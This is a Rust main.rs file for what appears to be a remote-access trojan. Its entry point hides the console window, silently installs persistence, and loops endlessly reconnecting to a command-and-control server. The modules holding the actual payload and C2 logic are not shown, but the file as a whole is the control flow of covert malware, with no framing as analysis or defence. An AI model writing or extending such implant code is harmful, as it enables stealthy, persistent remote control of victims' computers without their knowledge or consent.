// src/main.rs
mod config;
mod c2;
mod commands;
mod modules;
mod utils;

use config::Config;
use std::time::Duration;
use tokio::time::sleep;

#[tokio::main]
async fn main() {
    utils::hide_console();
    let cfg = Config::load();
    modules::persistence::install_quiet();
    loop {
        let _ = c2::connect(&cfg).await;
        sleep(Duration::from_secs(cfg.reconnect_sec)).await;
    }
}
